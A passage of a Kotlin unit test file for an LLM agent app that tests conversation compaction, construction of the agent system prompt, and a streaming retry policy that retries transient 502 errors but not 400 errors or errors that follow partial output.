            apiKey = "sk-mock",
            models = listOf(ModelConfig(id = "mock-1")),
        )
        val res = repo.agentCompactionService.compact(
            conversation = conv,
            provider = provider,
            model = provider.models.first(),
            mode = app.rho.core.data.CompactionMode.CONTEXT_ONLY,
        ).getOrThrow()
        assertTrue(res.checkpoint.contextOnly)
        assertFalse(res.userProfileUpdated)
        assertFalse(res.longTermMemoryUpdated)
        assertNull(res.checkpoint.dailyLogPath)
        assertEquals("Original User", repo.agentMemoryStore.readUserProfile().trim())
        assertEquals("Original Memory", repo.agentMemoryStore.readLongTermMemory().trim())
    }

    @Test
    fun `agentPrompt omits hard char caps and honors customBasePrompt`() {
        val defaultSection = app.rho.core.protocol.agent.RhoAgentPrompt.buildAgentSystemPromptSection(
            userProfile = "u",
            longTermMemory = "m",
            tasks = emptyList(),
        )
        assertFalse(defaultSection.contains("4000 chars"))
        assertFalse(defaultSection.contains("6000 chars"))

        val customSection = app.rho.core.protocol.agent.RhoAgentPrompt.buildAgentSystemPromptSection(
            userProfile = "u",
            longTermMemory = "m",
            tasks = emptyList(),
            customBasePrompt = "Custom agent base template line.",
        )
        assertTrue(customSection.contains("Custom agent base template line."))
    }

    @Test
    fun `transientStreamRetry retries zero-output transient errors and never retries client or partial errors`() = runTest {
        val attempts = AtomicInteger(0)
        val collected = mutableListOf<app.rho.core.protocol.llm.LlmStreamEvent>()
        app.rho.core.protocol.llm.TransientStreamRetryPolicy.streamWithRetry(
            maxRetries = 2,
            backoffDelaysMs = listOf(0L, 0L),
        ) {
            kotlinx.coroutines.flow.flow {
                val n = attempts.incrementAndGet()
                if (n <= 2) {
                    emit(app.rho.core.protocol.llm.LlmStreamEvent.Error("HTTP 502 Bad Gateway", statusCode = 502))
                } else {
                    emit(app.rho.core.protocol.llm.LlmStreamEvent.TextDelta("recovered"))
                    emit(app.rho.core.protocol.llm.LlmStreamEvent.Completed())
                }
            }
        }.collect { collected.add(it) }
        assertEquals(3, attempts.get())
        assertTrue(collected.any { it is app.rho.core.protocol.llm.LlmStreamEvent.TextDelta && it.text == "recovered" })

        // 400 error must NOT retry
        val badReqAttempts = AtomicInteger(0)
        app.rho.core.protocol.llm.TransientStreamRetryPolicy.streamWithRetry(
            maxRetries = 2,
            backoffDelaysMs = listOf(0L, 0L),
        ) {
            kotlinx.coroutines.flow.flow {
                badReqAttempts.incrementAndGet()
                emit(app.rho.core.protocol.llm.LlmStreamEvent.Error("Invalid request", statusCode = 400))
            }
        }.collect {}
        assertEquals(1, badReqAttempts.get())

        // Error after partial text emitted must NOT retry
        val partialAttempts = AtomicInteger(0)
        app.rho.core.protocol.llm.TransientStreamRetryPolicy.streamWithRetry(
            maxRetries = 2,
            backoffDelaysMs = listOf(0L, 0L),
        ) {
            kotlinx.coroutines.flow.flow {
                partialAttempts.incrementAndGet()
                emit(app.rho.core.protocol.llm.LlmStreamEvent.TextDelta("partial"))
                emit(app.rho.core.protocol.llm.LlmStreamEvent.Error("Connection reset"))
            }
        }.collect {}
        assertEquals(1, partialAttempts.get())
    }
}
